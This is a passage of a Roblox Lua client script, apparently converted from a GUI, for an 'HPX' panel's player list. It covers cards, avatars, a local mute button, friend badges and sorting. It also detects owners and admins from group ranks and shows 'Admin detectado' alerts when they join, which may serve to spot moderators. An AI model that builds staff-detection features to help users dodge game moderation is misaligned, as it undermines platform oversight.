local function XEEDT_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Jogadores.ListaJogadores
    local script = Instance.new("LocalScript")
    script.Name = "ListaJogadores"
    script.Parent = Converted["_Jogadores"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local Players = game:GetService("Players")
	local GroupService = game:GetService("GroupService")
	local TweenService = game:GetService("TweenService")
	local SoundService = game:GetService("SoundService")

	local localPlayer = Players.LocalPlayer
	local container = script.Parent

	local DEFAULT_CELL_PADDING = UDim2.new(0.01, 0, 0, 6)
	local DEFAULT_CELL_SIZE = UDim2.new(0.476, 0, 0, 51)
	local VISIBLE_ROWS = 3
	local MIN_CARD_HEIGHT = 34
	local DEFAULT_COLOR = Color3.fromRGB(48, 58, 82)
	local HOVER_COLOR = Color3.fromRGB(57, 68, 94)
	local SELECTED_COLOR = Color3.fromRGB(28, 33, 45)
	local DEFAULT_STROKE = Color3.fromRGB(61, 73, 99)
	local SELECTED_STROKE = Color3.fromRGB(105, 133, 185)
	local ADMIN_MIN_GROUP_RANK = 200
	local ALERT_MEMBERS = false
	local ALERT_DURATION = 3
	local ALERT_SOUND_ID = "rbxassetid://131390520971848"
	local FRIEND_ALERT_SOUND_ID = "rbxassetid://17208361335"
	local FRIEND_COLOR = Color3.fromRGB(99, 221, 147)

	-- IDs de administradores adicionais, se o jogo usar uma lista propria.
	local ADMIN_USER_IDS = {
		-- [123456789] = true,
	}

	local function make(className, name, parent, properties)
		local object = Instance.new(className)
		object.Name = name
		for property, value in pairs(properties or {}) do
			object[property] = value
		end
		object.Parent = parent
		return object
	end

	-- Cria a lista automaticamente quando ela ainda nao existe.
	local lista = container:FindFirstChild("Lista")
	if not lista or not lista:IsA("GuiObject") then
		if lista then
			lista:Destroy()
		end
		lista = make("ScrollingFrame", "Lista", container, {
			Position = UDim2.new(0, 0, 0, 0),
			Size = UDim2.new(1, 0, 1, 0),
		})
	end

	lista.BackgroundTransparency = 1
	lista.BorderSizePixel = 0
	lista.Active = true
	local listPadding = lista:FindFirstChildOfClass("UIPadding")
	if not listPadding then
		listPadding = make("UIPadding", "ListPadding", lista)
	end
	listPadding.PaddingTop = UDim.new(0, 10)
	listPadding.PaddingBottom = UDim.new(0, 10)
	listPadding.PaddingLeft = UDim.new(0, 10)
	listPadding.PaddingRight = UDim.new(0, 0)
	if lista:IsA("ScrollingFrame") then
		lista.ScrollingEnabled = true
		lista.ScrollingDirection = Enum.ScrollingDirection.Y
		lista.ScrollBarThickness = 5
		lista.VerticalScrollBarInset = Enum.ScrollBarInset.Always
		lista.ScrollBarImageColor3 = Color3.fromRGB(105, 120, 151)
		lista.ScrollBarImageTransparency = 0.25
		lista.ClipsDescendants = true
		lista.AutomaticCanvasSize = Enum.AutomaticSize.None
		lista.CanvasSize = UDim2.fromOffset(0, 0)
	end

	-- Preserve and use the real Banner template as the visual and size reference.
	local templateStorage = container:FindFirstChild("PlayerTemplateStorage")
	if not templateStorage or not templateStorage:IsA("Folder") then
		templateStorage = make("Folder", "PlayerTemplateStorage", container)
	end

	local bannerTemplate = lista:FindFirstChild("Banner") or templateStorage:FindFirstChild("Banner")
	if bannerTemplate and not bannerTemplate:IsA("GuiButton") then
		bannerTemplate.Parent = templateStorage
		bannerTemplate = nil
	end
	if not bannerTemplate then
		bannerTemplate = make("TextButton", "Banner", templateStorage, {
			Size = UDim2.fromOffset(201, 51),
			BackgroundColor3 = DEFAULT_COLOR,
			BorderSizePixel = 0,
			AutoButtonColor = false,
			Text = "",
		})
	end

	bannerTemplate.Visible = false
	bannerTemplate.Parent = templateStorage

	local function ensureTemplatePart(name, className, properties)
		local part = bannerTemplate:FindFirstChild(name, true)
		if not part or not part:IsA(className) then
			if part then
				part:Destroy()
			end
			part = make(className, name, bannerTemplate, properties)
		end
		for property, value in pairs(properties) do
			part[property] = value
		end
		return part
	end

	local fotoTemplate = ensureTemplatePart("Foto", "ImageLabel", {
		AnchorPoint = Vector2.new(0, 0.5),
		Position = UDim2.new(0.035, 0, 0.5, 0),
		Size = UDim2.new(0.18, 0, 0.74, 0),
		BackgroundColor3 = Color3.fromRGB(35, 43, 61),
		BorderSizePixel = 0,
		Image = "",
		ScaleType = Enum.ScaleType.Crop,
	})
	local fotoCorner = fotoTemplate:FindFirstChildOfClass("UICorner")
	if not fotoCorner then
		fotoCorner = make("UICorner", "PhotoCorner", fotoTemplate)
	end
	fotoCorner.CornerRadius = UDim.new(1, 0)
	local photoAspect = fotoTemplate:FindFirstChildOfClass("UIAspectRatioConstraint")
	if not photoAspect then
		photoAspect = make("UIAspectRatioConstraint", "PhotoAspect", fotoTemplate)
	end
	photoAspect.AspectRatio = 1
	pcall(function()
		photoAspect.DominantAxis = Enum.DominantAxis.Height
	end)
	local photoStroke = fotoTemplate:FindFirstChildOfClass("UIStroke")
	if not photoStroke then
		photoStroke = make("UIStroke", "PhotoOutline", fotoTemplate)
	end
	photoStroke.Color = Color3.fromRGB(89, 105, 137)
	photoStroke.Thickness = 1
	photoStroke.Transparency = 0.2

	local apelidoTemplate = ensureTemplatePart("Apelido", "TextLabel", {
		Position = UDim2.new(0.24, 0, 0.12, 0),
		Size = UDim2.new(0.72, 0, 0.38, 0),
		BackgroundTransparency = 1,
		Font = Enum.Font.GothamSemibold,
		Text = "DisplayName",
		TextColor3 = Color3.fromRGB(244, 246, 250),
		TextSize = 15,
		TextScaled = true,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextYAlignment = Enum.TextYAlignment.Center,
		TextTruncate = Enum.TextTruncate.AtEnd,
	})
	local nomeTemplate = ensureTemplatePart("Nome", "TextLabel", {
		Position = UDim2.new(0.24, 0, 0.55, 0),
		Size = UDim2.new(0.42, 0, 0.28, 0),
		BackgroundTransparency = 1,
		Font = Enum.Font.Gotham,
		Text = "Username",
		TextColor3 = Color3.fromRGB(169, 181, 203),
		TextSize = 11,
		TextScaled = true,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextYAlignment = Enum.TextYAlignment.Center,
		TextTruncate = Enum.TextTruncate.AtEnd,
	})
	local cargoTemplate = ensureTemplatePart("Cargo", "TextLabel", {
		AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.new(0.96, 0, 0.69, 0),
		Size = UDim2.new(0.28, 0, 0.34, 0),
		BackgroundColor3 = Color3.fromRGB(54, 64, 84),
		BorderSizePixel = 0,
		Font = Enum.Font.GothamBold,
		Text = "Membro",
		TextColor3 = Color3.fromRGB(203, 212, 228),
		TextSize = 9,
		TextScaled = true,
		TextXAlignment = Enum.TextXAlignment.Center,
		TextYAlignment = Enum.TextYAlignment.Center,
		TextTruncate = Enum.TextTruncate.AtEnd,
	})
	local cargoCorner = cargoTemplate:FindFirstChildOfClass("UICorner")
	if not cargoCorner then
		cargoCorner = make("UICorner", "CargoCorner", cargoTemplate)
	end
	cargoCorner.CornerRadius = UDim.new(0, 6)

	local textSizeLimits = {
		[apelidoTemplate] = { MinTextSize = 8, MaxTextSize = 15 },
		[nomeTemplate] = { MinTextSize = 7, MaxTextSize = 11 },
		[cargoTemplate] = { MinTextSize = 7, MaxTextSize = 10 },
	}
	for label, limits in pairs(textSizeLimits) do
		local constraint = label:FindFirstChildOfClass("UITextSizeConstraint")
		if not constraint then
			constraint = make("UITextSizeConstraint", "TextSizeLimit", label)
		end
		constraint.MinTextSize = limits.MinTextSize
		constraint.MaxTextSize = limits.MaxTextSize
	end

	local templateCorner = bannerTemplate:FindFirstChildOfClass("UICorner")
	if not templateCorner then
		templateCorner = make("UICorner", "CardCorner", bannerTemplate)
	end
	templateCorner.CornerRadius = UDim.new(0, 10)
	local templateStroke = bannerTemplate:FindFirstChildOfClass("UIStroke")
	if not templateStroke then
		templateStroke = make("UIStroke", "CardStroke", bannerTemplate)
	end
	templateStroke.Color = DEFAULT_STROKE
	templateStroke.Thickness = 1
	templateStroke.Transparency = 0.15
	local templateMark = bannerTemplate:FindFirstChild("SelectedMark")
	if not templateMark then
		templateMark = make("Frame", "SelectedMark", bannerTemplate)
	end
	templateMark.Position = UDim2.new(0, 0, 0.15, 0)
	templateMark.Size = UDim2.new(0, 3, 0.7, 0)
	templateMark.BackgroundColor3 = SELECTED_STROKE
	templateMark.BorderSizePixel = 0
	templateMark.Visible = false
	local templateMarkCorner = templateMark:FindFirstChildOfClass("UICorner")
	if not templateMarkCorner then
		templateMarkCorner = make("UICorner", "Corner", templateMark)
	end
	templateMarkCorner.CornerRadius = UDim.new(1, 0)

	local grid
	for _, child in ipairs(lista:GetChildren()) do
		if child:IsA("UIGridLayout") then
			if grid then
				child:Destroy()
			else
				grid = child
			end
		elseif child:IsA("UIListLayout") then
			child:Destroy()
		elseif child:IsA("GuiButton") and (
			child.Name == "Banner"
				or child:GetAttribute("PlayerCard")
				or (child:FindFirstChild("Apelido") and child:FindFirstChild("Nome"))
			) then
			child:Destroy()
		end
	end

	if not grid then
		grid = make("UIGridLayout", "PlayerGrid", lista)
	end
	grid.CellSize = DEFAULT_CELL_SIZE
	grid.CellPadding = DEFAULT_CELL_PADDING
	grid.FillDirection = Enum.FillDirection.Horizontal
	grid.FillDirectionMaxCells = 2
	grid.VerticalAlignment = Enum.VerticalAlignment.Top
	grid.SortOrder = Enum.SortOrder.LayoutOrder

	local cmdsFolder = container:FindFirstChild("Comandos")
	if not cmdsFolder then
		cmdsFolder = make("Folder", "Comandos", container)
	end

	local selectedValue = cmdsFolder:FindFirstChild("PlayerSelecionado")
	if selectedValue and not selectedValue:IsA("StringValue") then
		selectedValue:Destroy()
		selectedValue = nil
	end
	if not selectedValue then
		selectedValue = make("StringValue", "PlayerSelecionado", cmdsFolder, { Value = "" })
	end

	local selectedPlayer = nil
	local cardsByPlayer = {}
	local roleByPlayer = {}
	local friendByPlayer = {}
	local connectionsByPlayer = {}
	local running = true
	local creatorGroupId = game.CreatorType == Enum.CreatorType.Group and game.CreatorId or nil
	local creatorGroupOwnerId = nil
	local alertRolesByPlayer = {}
	local alertQueue = {}
	local processingAlerts = false
	local notificationGui = nil
	local notificationSound = nil

	local listLayoutConnections = {}
	if lista:IsA("ScrollingFrame") then
		local updateQueued = false
		local function queueListLayout()
			if updateQueued then
				return
			end
			updateQueued = true
			task.defer(function()
				updateQueued = false
				if not running or grid.Parent ~= lista or not lista.Parent then
					return
				end

				local windowHeight = lista.AbsoluteWindowSize.Y
				if windowHeight <= 0 then
					return
				end

				local verticalPadding = listPadding.PaddingTop.Offset + listPadding.PaddingBottom.Offset
				local rowGaps = grid.CellPadding.Y.Offset * (VISIBLE_ROWS - 1)
				local cardHeight = math.max(
					MIN_CARD_HEIGHT,
					math.floor((windowHeight - verticalPadding - rowGaps) / VISIBLE_ROWS)
				)
				-- A altura dos cards depende da janela, mesmo quando o canvas cresce.
				grid.CellSize = UDim2.new(DEFAULT_CELL_SIZE.X.Scale, DEFAULT_CELL_SIZE.X.Offset, 0, cardHeight)

				local canvasHeight = math.ceil(grid.AbsoluteContentSize.Y) + verticalPadding
				lista.CanvasSize = UDim2.fromOffset(0, canvasHeight)
				local maxScroll = math.max(0, canvasHeight - windowHeight)
				if lista.CanvasPosition.Y > maxScroll then
					lista.CanvasPosition = Vector2.new(0, maxScroll)
				end
			end)
		end

		listLayoutConnections = {
			lista:GetPropertyChangedSignal("AbsoluteWindowSize"):Connect(queueListLayout),
			grid:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(queueListLayout),
			lista.ChildAdded:Connect(queueListLayout),
			lista.ChildRemoved:Connect(queueListLayout),
		}
		if container:IsA("GuiObject") then
			table.insert(listLayoutConnections, container:GetPropertyChangedSignal("Visible"):Connect(queueListLayout))
		end

		local searchBox = container:FindFirstChild("BuscarJogador") or container:FindFirstChild("SearchBox")
		if searchBox and searchBox:IsA("TextBox") then
			table.insert(listLayoutConnections, searchBox:GetPropertyChangedSignal("Text"):Connect(function()
				lista.CanvasPosition = Vector2.zero
				queueListLayout()
			end))
		end
		queueListLayout()
	end

	local function alertTween(object, properties, duration, style, direction)
		local tween = TweenService:Create(object, TweenInfo.new(
			duration, style or Enum.EasingStyle.Quint, direction or Enum.EasingDirection.Out
			), properties)
		tween:Play()
		return tween
	end

	local function getNotificationGui()
		if notificationGui and notificationGui.Parent then
			return notificationGui
		end
		local panelGui = container:FindFirstAncestorOfClass("ScreenGui")
		local guiParent = panelGui and panelGui.Parent or localPlayer:FindFirstChildOfClass("PlayerGui")
		if not guiParent then
			return nil
		end
		-- A separate ScreenGui keeps alerts visible when the player panel is closed.
		notificationGui = make("ScreenGui", "HPXPlayerAlerts", guiParent, {
			DisplayOrder = math.max(200, panelGui and panelGui.DisplayOrder + 1 or 200),
			ResetOnSpawn = false,
			IgnoreGuiInset = true,
			ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
		})
		return notificationGui
	end

	local function playAlertSound(role)
		pcall(function()
			if not notificationSound or not notificationSound.Parent then
				notificationSound = make("Sound", "HPXPlayerAlertSound", SoundService, {
					SoundId = ALERT_SOUND_ID,
					Volume = 0.65,
					Looped = false,
				})
			end
			local sound = notificationSound
			sound:Stop()
			sound.SoundId = role == "Amigo" and FRIEND_ALERT_SOUND_ID or ALERT_SOUND_ID
			sound:Play()
			if role ~= "Amigo" then
				task.delay(1.5, function()
					if running and notificationSound == sound and sound.Parent then
						sound:Stop()
					end
				end)
			end
		end)
	end

	local function showPlayerAlert(player, role, joined)
		local gui = getNotificationGui()
		if not gui then
			return
		end
		local isFriendAlert = role == "Amigo"
		local color = isFriendAlert and FRIEND_COLOR
			or role == "Dono" and Color3.fromRGB(255, 82, 82)
			or role == "Admin" and Color3.fromRGB(255, 160, 65)
			or Color3.fromRGB(105, 153, 255)
		local outlineColor = color
		local title = isFriendAlert and (joined and "Amigo entrou" or "Amigo no servidor")
			or (role == "Membro" and "Jogador entrou" or role .. " detectado")
		local toast = make("CanvasGroup", "PlayerAlert", gui, {
			AnchorPoint = Vector2.new(1, 0),
			Position = UDim2.new(1, 460, 0, 26),
			Size = UDim2.new(1, -52, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundColor3 = Color3.fromRGB(0, 0, 0),
			BackgroundTransparency = 0,
			GroupTransparency = 1,
			BorderSizePixel = 0,
		})
		make("UISizeConstraint", "WidthLimit", toast, { MaxSize = Vector2.new(430, math.huge) })
		make("UICorner", "Corner", toast, { CornerRadius = UDim.new(0, 18) })
		local outline = make("UIStroke", "Outline", toast, {
			Color = Color3.new(1, 1, 1), Transparency = 0.3, Thickness = 1.3,
		})
		make("UIGradient", "OutlineGradient", outline, {
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, outlineColor),
				ColorSequenceKeypoint.new(0.5, Color3.new(1, 1, 1)),
				ColorSequenceKeypoint.new(1, outlineColor),
			}),
		})
		local icon = make("Frame", "AlertIcon", toast, {
			Size = UDim2.fromOffset(34, 34), Position = UDim2.fromOffset(14, 12),
			BackgroundColor3 = color, BackgroundTransparency = 0.78, BorderSizePixel = 0,
		})
		make("UICorner", "Corner", icon, { CornerRadius = UDim.new(1, 0) })
		make("UIStroke", "Outline", icon, { Color = color, Transparency = 0.35, Thickness = 1.3 })
		make("TextLabel", "Glyph", icon, {
			Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1,
			Text = "!", TextColor3 = color, Font = Enum.Font.GothamBold, TextSize = 24,
		})
		local content = make("Frame", "Content", toast, {
			Position = UDim2.fromOffset(60, 10), Size = UDim2.new(1, -76, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
		})
		make("UIListLayout", "Layout", content, {
			SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 4),
		})
		make("TextLabel", "Title", content, {
			Size = UDim2.new(1, 0, 0, 20), BackgroundTransparency = 1, LayoutOrder = 1,
			Text = title,
			TextColor3 = Color3.new(1, 1, 1), Font = Enum.Font.GothamBold, TextSize = 16,
			TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd,
		})
		make("TextLabel", "Message", content, {
			Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1, LayoutOrder = 2,
			Text = player.DisplayName .. " "
				.. (joined and "entrou no servidor." or "esta no servidor."),
			TextColor3 = Color3.new(1, 1, 1), Font = Enum.Font.Gotham, TextSize = 13,
			TextWrapped = true, TextXAlignment = Enum.TextXAlignment.Left,
			TextYAlignment = Enum.TextYAlignment.Top,
		})
		make("Frame", "Spacer", content, {
			Size = UDim2.new(1, 0, 0, 4), BackgroundTransparency = 1, LayoutOrder = 3,
		})
		local track = make("Frame", "ProgressTrack", content, {
			Size = UDim2.new(1, 0, 0, 3), BackgroundColor3 = Color3.fromRGB(54, 54, 60),
			BackgroundTransparency = 0.85, BorderSizePixel = 0, LayoutOrder = 4,
		})
		make("UICorner", "Corner", track, { CornerRadius = UDim.new(1, 0) })
		local progress = make("Frame", "Progress", track, {
			Size = UDim2.fromScale(1, 1), BackgroundColor3 = color, BorderSizePixel = 0,
		})
		make("UICorner", "Corner", progress, { CornerRadius = UDim.new(1, 0) })
		make("Frame", "BottomPadding", content, {
			Size = UDim2.new(1, 0, 0, 8), BackgroundTransparency = 1, LayoutOrder = 5,
		})
		alertTween(toast, { Position = UDim2.new(1, -26, 0, 26), GroupTransparency = 0 }, 0.42, Enum.EasingStyle.Back)
		alertTween(progress, { Size = UDim2.fromScale(0, 1) }, ALERT_DURATION, Enum.EasingStyle.Linear)
		playAlertSound(role)
		task.wait(ALERT_DURATION)
		if not running or not toast.Parent then
			return
		end
		alertTween(toast, { Position = UDim2.new(1, 460, 0, 26), GroupTransparency = 1 }, 0.32,
		Enum.EasingStyle.Quint, Enum.EasingDirection.In)
		task.wait(0.38)
		toast:Destroy()
	end

	local function enqueuePlayerAlert(player, role, joined)
		table.insert(alertQueue, { Player = player, Role = role, Joined = joined })
		if processingAlerts then
			return
		end
		processingAlerts = true
		task.spawn(function()
			while running and #alertQueue > 0 do
				local entry = table.remove(alertQueue, 1)
				local current = entry.Role == "Amigo" and friendByPlayer[entry.Player] == true
					or roleByPlayer[entry.Player] == entry.Role
				if entry.Player.Parent == Players and current then
					pcall(showPlayerAlert, entry.Player, entry.Role, entry.Joined)
				end
			end
			processingAlerts = false
		end)
	end

	local function notifyPlayerRole(player, role)
		local previousRole = alertRolesByPlayer[player]
		alertRolesByPlayer[player] = role
		if player == localPlayer or previousRole == role or (role == "Membro" and not ALERT_MEMBERS) then
			return
		end
		enqueuePlayerAlert(player, role)
	end

	local function setCardRole(badge, role)
		if not badge or not badge.Parent then
			return
		end
		badge.Text = role
		if role == "Dono" then
			badge.BackgroundColor3 = Color3.fromRGB(104, 79, 35)
			badge.TextColor3 = Color3.fromRGB(255, 224, 150)
		elseif role == "Admin" then
			badge.BackgroundColor3 = Color3.fromRGB(91, 57, 48)
			badge.TextColor3 = Color3.fromRGB(255, 190, 160)
		elseif role == "Amigo" then
			badge.BackgroundColor3 = Color3.fromRGB(29, 75, 49)
			badge.TextColor3 = FRIEND_COLOR
		else
			badge.BackgroundColor3 = Color3.fromRGB(54, 64, 84)
			badge.TextColor3 = Color3.fromRGB(203, 212, 228)
		end
	end

	local function updateCardBadge(player, card)
		local role = roleByPlayer[player] or "Membro"
		if role == "Membro" and friendByPlayer[player] then
			role = "Amigo"
		end
		setCardRole(card:FindFirstChild("Cargo", true), role)
	end

	local function sortPlayerCards()
		local rolePriority = { Dono = 1, Admin = 2, Membro = 3 }
		local entries = {}
		for player, card in pairs(cardsByPlayer) do
			table.insert(entries, {
				Player = player,
				Card = card,
				IsFriend = friendByPlayer[player] == true,
				Priority = rolePriority[roleByPlayer[player]] or 3,
			})
		end
		table.sort(entries, function(a, b)
			if a.IsFriend ~= b.IsFriend then
				return a.IsFriend
			end
			if a.Priority ~= b.Priority then
				return a.Priority < b.Priority
			end
			local nameA = string.lower(a.Player.DisplayName .. a.Player.Name)
			local nameB = string.lower(b.Player.DisplayName .. b.Player.Name)
			if nameA ~= nameB then
				return nameA < nameB
			end
			return a.Player.UserId < b.Player.UserId
		end)
		for index, entry in ipairs(entries) do
			entry.Card.LayoutOrder = index
		end
	end

	local function updateFriendship(player, card, joined)
		if player == localPlayer then
			return
		end
		task.spawn(function()
			local success, isFriend = pcall(function()
				return localPlayer:IsFriendsWithAsync(player.UserId)
			end)
			if not success or not running or cardsByPlayer[player] ~= card or not card.Parent then
				return
			end
			local wasFriend = friendByPlayer[player]
			friendByPlayer[player] = isFriend == true
			updateCardBadge(player, card)
			sortPlayerCards()
			if isFriend and not wasFriend then
				enqueuePlayerAlert(player, "Amigo", joined)
			end
		end)
	end

	local function updateRole(player, card)
		if not running then
			return
		end
		local badge = card and card:FindFirstChild("Cargo")
		if not badge then
			return
		end

		task.spawn(function()
			local groupRank = 0
			local groupRoles = {}
			if creatorGroupId then
				local rolesOK, groupData = pcall(function()
					return GroupService:GetRolesInGroupAsync(player.UserId, creatorGroupId)
				end)
				if rolesOK and type(groupData) == "table" then
					for _, role in ipairs(groupData.Roles or {}) do
						local roleName = tostring(role.Name or "")
						local roleRank = tonumber(role.Rank) or 0
						table.insert(groupRoles, roleName)
						groupRank = math.max(groupRank, roleRank)
					end
				end
			end

			local customRole = tostring(player:GetAttribute("ExperienceRole") or player:GetAttribute("Role") or "")
			local roleText = string.lower(table.concat(groupRoles, " ") .. " " .. customRole)
			local isOwner = (game.CreatorType == Enum.CreatorType.User and player.UserId == game.CreatorId)
				or (creatorGroupOwnerId ~= nil and player.UserId == creatorGroupOwnerId)
				or (creatorGroupId ~= nil and groupRank >= 255)
				or roleText:find("owner", 1, true) ~= nil
				or roleText:find("dono", 1, true) ~= nil

			local hasAdminRole = roleText:find("admin", 1, true) ~= nil
				or roleText:find("adm", 1, true) ~= nil
				or roleText:find("moderator", 1, true) ~= nil
				or roleText:find("moderador", 1, true) ~= nil
			local isAdmin = ADMIN_USER_IDS[player.UserId] == true
				or player:GetAttribute("Admin") == true
				or player:GetAttribute("IsAdmin") == true
				or hasAdminRole
				or (creatorGroupId ~= nil and groupRank >= ADMIN_MIN_GROUP_RANK)

			if not running or cardsByPlayer[player] ~= card or not card.Parent then
				return
			end
			if isOwner then
				roleByPlayer[player] = "Dono"
			elseif isAdmin then
				roleByPlayer[player] = "Admin"
			else
				roleByPlayer[player] = "Membro"
			end
			updateCardBadge(player, card)
			sortPlayerCards()
			notifyPlayerRole(player, roleByPlayer[player])
		end)
	end

	local function applySelection(player)
		if selectedPlayer and cardsByPlayer[selectedPlayer] then
			local oldCard = cardsByPlayer[selectedPlayer]
			oldCard.BackgroundColor3 = DEFAULT_COLOR
			local oldStroke = oldCard:FindFirstChildOfClass("UIStroke")
			if oldStroke then
				oldStroke.Color = DEFAULT_STROKE
			end
			local oldMark = oldCard:FindFirstChild("SelectedMark")
			if oldMark then
				oldMark.Visible = false
			end
		end

		selectedPlayer = player
		if selectedPlayer and cardsByPlayer[selectedPlayer] then
			local newCard = cardsByPlayer[selectedPlayer]
			newCard.BackgroundColor3 = SELECTED_COLOR
			local newStroke = newCard:FindFirstChildOfClass("UIStroke")
			if newStroke then
				newStroke.Color = SELECTED_STROKE
			end
			local newMark = newCard:FindFirstChild("SelectedMark")
			if newMark then
				newMark.Visible = true
			end
			selectedValue.Value = selectedPlayer.Name
		else
			selectedPlayer = nil
			selectedValue.Value = ""
		end
	end

	local function addConnection(player, connection)
		connectionsByPlayer[player] = connectionsByPlayer[player] or {}
		table.insert(connectionsByPlayer[player], connection)
	end

	local function setupVoiceButton(player, card, displayName)
		if not localPlayer or player == localPlayer then
			return
		end

		displayName.Size = UDim2.new(0.42, 0, 0.38, 0)

		local muteButton = make("TextButton", "MuteVoiceButton", card, {
			AnchorPoint = Vector2.new(1, 0.5),
			Position = UDim2.new(0.96, 0, 0.31, 0),
			Size = UDim2.new(0.28, 0, 0.34, 0),
			BorderSizePixel = 0,
			Font = Enum.Font.GothamBold,
			TextColor3 = Color3.fromRGB(244, 246, 250),
			TextScaled = true,
			ZIndex = card.ZIndex + 1,
		})
		make("UICorner", "Corner", muteButton, { CornerRadius = UDim.new(0, 6) })
		make("UITextSizeConstraint", "TextSizeLimit", muteButton, { MaxTextSize = 10 })

		local muted = false
		local voiceInput
		local previousVolume
		local volumeConnection

		local function restoreVolume()
			if volumeConnection then
				volumeConnection:Disconnect()
				volumeConnection = nil
			end
			if voiceInput and previousVolume ~= nil and voiceInput.Volume == 0 then
				voiceInput.Volume = previousVolume
			end
			previousVolume = nil
		end

		local function muteInput()
			local input = voiceInput
			previousVolume = input.Volume
			-- O Volume e alterado somente neste cliente.
			input.Volume = 0
			volumeConnection = input:GetPropertyChangedSignal("Volume"):Connect(function()
				if input.Volume ~= 0 then
					previousVolume = input.Volume
					input.Volume = 0
				end
			end)
		end

		local function refreshVoiceButton()
			local input = player:FindFirstChildOfClass("AudioDeviceInput")
			if input ~= voiceInput then
				restoreVolume()
				voiceInput = input
				if voiceInput and muted then
					muteInput()
				end
			end

			local available = voiceInput ~= nil
			muteButton.Interactable = available
			muteButton.Selectable = available
			muteButton.AutoButtonColor = available
			muteButton.TextTransparency = available and 0 or 0.35
			muteButton.Text = available and (muted and "Mutado" or "Mutar") or "Sem voz"
			muteButton.BackgroundColor3 = available and muted and Color3.fromRGB(116, 51, 63) or DEFAULT_STROKE
		end

		local function onVoiceChildChanged(child)
			if child:IsA("AudioDeviceInput") then
				refreshVoiceButton()
			end
		end

		addConnection(player, player.ChildAdded:Connect(onVoiceChildChanged))
		addConnection(player, player.ChildRemoved:Connect(onVoiceChildChanged))
		addConnection(player, muteButton.Activated:Connect(function()
			if not voiceInput then
				return
			end

			muted = not muted
			if muted then
				muteInput()
			else
				restoreVolume()
			end
			refreshVoiceButton()
		end))
		card.Destroying:Connect(restoreVolume)

		refreshVoiceButton()
	end

	local function createPlayerCard(player, joined)
		if not running or cardsByPlayer[player] then
			return
		end

		local card = bannerTemplate:Clone()
		card.Name = player.Name
		card.BackgroundColor3 = DEFAULT_COLOR
		card.BorderSizePixel = 0
		card.AutoButtonColor = false
		if card:IsA("TextButton") then
			card.Text = ""
		end
		card.Visible = true
		card.ClipsDescendants = true
		card:SetAttribute("PlayerCard", true)
		card:SetAttribute("PlayerUserId", player.UserId)
		local foto = card:FindFirstChild("Foto", true)
		local apelido = card:FindFirstChild("Apelido", true)
		local nome = card:FindFirstChild("Nome", true)
		local badge = card:FindFirstChild("Cargo", true)
		local stroke = card:FindFirstChildOfClass("UIStroke")
		if not stroke then
			stroke = make("UIStroke", "CardStroke", card, {
				Color = DEFAULT_STROKE,
				Thickness = 1,
				Transparency = 0.15,
			})
		end
		local selectedMark = card:FindFirstChild("SelectedMark")
		if not selectedMark then
			selectedMark = make("Frame", "SelectedMark", card, {
				Position = UDim2.new(0, 0, 0.15, 0),
				Size = UDim2.new(0, 3, 0.7, 0),
				BackgroundColor3 = SELECTED_STROKE,
				BorderSizePixel = 0,
				Visible = false,
			})
			make("UICorner", "Corner", selectedMark, { CornerRadius = UDim.new(1, 0) })
		end
		selectedMark.Visible = false
		if apelido then apelido.Text = player.DisplayName end
		if nome then nome.Text = player.Name end
		if foto then foto.Image = "" end
		setCardRole(badge, "Membro")
		setupVoiceButton(player, card, apelido)
		card.Parent = lista

		cardsByPlayer[player] = card
		roleByPlayer[player] = "Membro"
		sortPlayerCards()
		addConnection(player, card.Activated:Connect(function()
			if selectedPlayer == player then
				applySelection(nil)
			else
				applySelection(player)
			end
		end))
		card.MouseEnter:Connect(function()
			if selectedPlayer ~= player then
				card.BackgroundColor3 = HOVER_COLOR
			end
		end)
		card.MouseLeave:Connect(function()
			if selectedPlayer ~= player then
				card.BackgroundColor3 = DEFAULT_COLOR
			end
		end)

		addConnection(player, player:GetPropertyChangedSignal("DisplayName"):Connect(function()
			if apelido.Parent then
				apelido.Text = player.DisplayName
			end
		end))
		addConnection(player, player:GetPropertyChangedSignal("Name"):Connect(function()
			if nome.Parent then
				nome.Text = player.Name
				card.Name = player.Name
			end
			if selectedPlayer == player then
				selectedValue.Value = player.Name
			end
		end))
		for _, attributeName in ipairs({ "Role", "ExperienceRole", "Admin", "IsAdmin" }) do
			addConnection(player, player:GetAttributeChangedSignal(attributeName):Connect(function()
				updateRole(player, card)
			end))
		end

		task.spawn(function()
			if not running then
				return
			end
			local success, image = pcall(function()
				return Players:GetUserThumbnailAsync(
					player.UserId,
					Enum.ThumbnailType.HeadShot,
					Enum.ThumbnailSize.Size150x150
				)
			end)
			if success and foto.Parent and cardsByPlayer[player] == card then
				foto.Image = image
			end
		end)

		updateRole(player, card)
		updateFriendship(player, card, joined)
	end

	local function removePlayerCard(player)
		if selectedPlayer == player then
			applySelection(nil)
		end
		local connections = connectionsByPlayer[player]
		if connections then
			for _, connection in ipairs(connections) do
				connection:Disconnect()
			end
			connectionsByPlayer[player] = nil
		end
		local card = cardsByPlayer[player]
		cardsByPlayer[player] = nil
		roleByPlayer[player] = nil
		friendByPlayer[player] = nil
		alertRolesByPlayer[player] = nil
		if card then
			card:Destroy()
		end
		sortPlayerCards()
	end

	local previousSelection = selectedValue.Value
	for _, player in ipairs(Players:GetPlayers()) do
		createPlayerCard(player)
		if player.Name == previousSelection then
			applySelection(player)
		end
	end
	if previousSelection ~= "" and not selectedPlayer then
		selectedValue.Value = ""
	end

	local playerAddedConnection = Players.PlayerAdded:Connect(function(player)
		createPlayerCard(player, true)
	end)
	local playerRemovingConnection = Players.PlayerRemoving:Connect(removePlayerCard)

	script.Destroying:Connect(function()
		running = false
		for _, connection in ipairs(listLayoutConnections) do
			connection:Disconnect()
		end
		table.clear(alertQueue)
